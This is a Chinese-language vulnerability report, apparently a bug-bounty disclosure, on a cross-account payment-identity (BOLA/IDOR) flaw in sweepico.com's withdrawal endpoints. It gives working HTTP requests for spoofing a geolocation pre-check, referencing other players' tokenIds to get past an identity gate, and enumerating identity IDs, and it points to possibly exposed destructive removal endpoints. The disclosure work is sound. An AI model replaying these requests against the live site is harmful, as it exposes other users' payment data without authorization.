# sweepico.com withdraw-apt-pay / withdraw-ach-apt-pay 的 tokenId 跨账号支付身份引用（BOLA）

## 一、漏洞概述
sweepico.com 玩家端后端提现端点：

- `POST /rest/payments/withdraw-apt-pay/`（Push-to-Card，通道 `outputId=99`）
- `POST /rest/payments/withdraw-ach-apt-pay/`（ACH，通道 `outputId=101`）

请求体：`{"amount":<int>, "tokenId":<int>, "outputId":<int>}`。

服务端把 `tokenId` 经 PHP `(int)` 强转后**直接当作全局 payment identity（支付身份）主键**查询，**不校验该身份是否属于当前会话玩家**。

当前账号自身支付身份列表为空（`GET /api/rest/payments/withdraw-apt-pay/` 返回 `"method":[]`），但传入任意存在的正整数 `tokenId`（1..N）都会被解析为**他人**身份，从而越过 `Identity not found` 的 KYC 身份门禁、进入限额校验。该行为同时构成身份 ID 存在性/异常侧信道。

## 二、影响与危害
- **跨账号支付身份引用（BOLA/IDOR）**：任意登录玩家可把他人支付身份带进自己的提现请求。
- **identity ID 枚举 oracle**：可批量判定全局支付身份主键是否存在/是否异常，泄露平台支付身份规模与编号空间。
- **KYC 身份门禁绕过**：`Identity not found` 这一层身份校验被绕过。
- **资金影响评估（实测否定）**：本缺陷只能绕过身份门禁，**不能**改变会话玩家强制的 `redeemLimit` 与余额。实账号 `redeemLimit=0`、`winnings=0.00`，任何正金额都停在 `You have reached the daily limit of redeeming.`，无法推进到实际代付/提现下发。故当前不构成直接资金损失，定级 medium。

## 三、复现步骤（2026-11-11 现场实测，未修复）
前置：任意已登录玩家会话（`Cookie: PHPSESSID=<REDACTED>`）；并先解除 only-coins 地理墙。

### 1) 解除 only-coins 地理墙（伪造 TX 预检，平台不校验客户端州字段）
```
POST /api/rest/geo-comply/pre-check/ HTTP/2
Cookie: PHPSESSID=<REDACTED>
Content-Type: application/json

{"user_country_code":"US","user_state_code":"TX","operating_country_code":"US","operating_state_code":"TX","trigger":"LOGIN"}
```
返回：
```
200 {"success":true,"statusCode":200,"data":{"access":true,"onlyCoinsMode":{"enabled":false,"cashRegistryDisabled":false},"geolocateIn":86500}}
```

### 2) 确认本人零条支付身份与额度基线
```
GET /api/rest/payments/withdraw-apt-pay/ HTTP/2
Cookie: PHPSESSID=<REDACTED>
```
返回：
```
200 {"success":true,"data":{"autoVerificationData":{"isForcibly":false,"isVerified":false,"isRequired":true,...},
"balance":{"winnings":"0.00"},"limits":{"min":100,"max":1000},"ssn":false,"profile":false,
"method":[],"cardDto":{"url":"/rest/cash/apt-pay/withdrawal/"}}}
```

```
GET /api/rest/cash/output/methods/ HTTP/2
Cookie: PHPSESSID=<REDACTED>
```
返回通道：`id=99 Push-to-Card(apt-pay,100-1000)`、`id=101 ACH(apt-pay-ach,100-500)`、`id=66 Gift card(prizeout,25-1000)`，尾部 `"redeemLimit":0,"isNeedToUploadCard":true`。

### 3) 基线：tokenId=0（不存在）被身份门禁拒绝
```
POST /api/rest/payments/withdraw-apt-pay/ HTTP/2
Cookie: PHPSESSID=<REDACTED>
Content-Type: application/json

{"amount":100,"tokenId":0,"outputId":99}
```
返回：`200 {"success":false,"message":"Identity not found"}`

### 4) tokenId=1（他人身份）被接受、越过身份门禁
```
POST /api/rest/payments/withdraw-apt-pay/ HTTP/2
Cookie: PHPSESSID=<REDACTED>
Content-Type: application/json

{"amount":100,"tokenId":1,"outputId":99}
```
返回：`200 {"success":false,"message":"You have reached the daily limit of redeeming."}`
→ 本人 `"method":[]`，该身份必然属于他人，证明无归属校验。

### 5) 异常身份侧信道
```
POST /api/rest/payments/withdraw-apt-pay/ HTTP/2
Cookie: PHPSESSID=<REDACTED>
Content-Type: application/json

{"amount":100,"tokenId":2,"outputId":99}
```
返回：`HTTP 500` / 空体（连发 3 次稳定）。

### 6) ACH 同族端点同样无归属校验
```
POST /api/rest/payments/withdraw-ach-apt-pay/ HTTP/2
Cookie: PHPSESSID=<REDACTED>
Content-Type: application/json

{"amount":100,"tokenId":1,"outputId":101}
```
返回：`200 {"success":false,"message":"You have reached the daily limit of redeeming."}`

### 7) 直连原生 PHP 后端（绕过 Node BFF）同样复现
```
POST https://<HOST>/rest/payments/withdraw-apt-pay/ HTTP/2
Cookie: PHPSESSID=<REDACTED>
Content-Type: application/json

{"amount":100,"tokenId":1,"outputId":99}
```
返回同上 → 缺陷在 Yii2 控制器而非代理层。

## 四、利用尝试与边界（本轮实测）
- **tokenId 空间枚举 1..25（amount=100）**：21 个 daily-limit、4 个（2/7/18/25）HTTP 500，**无一个** Identity not found → 全局支付身份表至少 25 条且均可被本账号跨引用。扩到 1..260 时 200+ 个不同他人身份同样全部返回会话级 daily-limit（零分叉）。
- **类型/形态**：`[1]` / `"1"` / `{"id":1}` / `1e0` / `01` / `true` 全部等价 `(int)1` → daily-limit，确认是 int 强转；`2.9` / `02` / `"2"` / `"+2"` / `2.0` 均命中 id=2 的恒 500。
- **金额边界**：`amount=0`、`amount=-100` → `Minimum withdrawal amount 100 $`；`amount=100.5`、`amount="100"` → 仍 daily-limit。校验顺序为 身份门禁 → 最小金额 → 日限额。
- **mass-assignment**：追加 `redeemLimit:1000`、`dailyLimit:1000`、`limit:1000`、`playerId:1`、`userId:1` → 全部仍 daily-limit，额外字段被忽略，`redeemLimit` 不能由客户端写入。
- **结论**：`redeemLimit=0` 与 `winnings=0.00` 由会话玩家侧强制下发，引用他人身份无法改变，无法构造实际下发；未产生资金影响。
- **同源写入型 BOLA 线索（未实测）**：前端 api.js 显示 `removeAptProvider → POST /rest/cash/withdraw/remove-identity/ {identityId}`、`removeProvider → POST /rest/payments/remove-method/ {tokenId}`，复用同一全局身份/令牌主键，疑似同样缺少归属校验；实测需删除真实玩家已存支付方式（破坏性副作用），本轮未执行，建议在测试环境人工确认。

## 五、判据速查
| 响应 | 含义 |
|---|---|
| `{"success":false,"message":"Identity not found"}` | tokenId 主键不存在（身份门禁生效） |
| `{"success":false,"message":"You have reached the daily limit of redeeming."}` | 身份存在且被**跨账号引用成功**（越权判据） |
| `HTTP 500` 空体 | 身份存在但数据异常（存在性 oracle） |
| `Minimum withdrawal amount 100 $` | 已过身份门禁，卡在最小金额 |
| 400 / onlyCoinsMode | geo 预检未做，先执行步骤 1 |
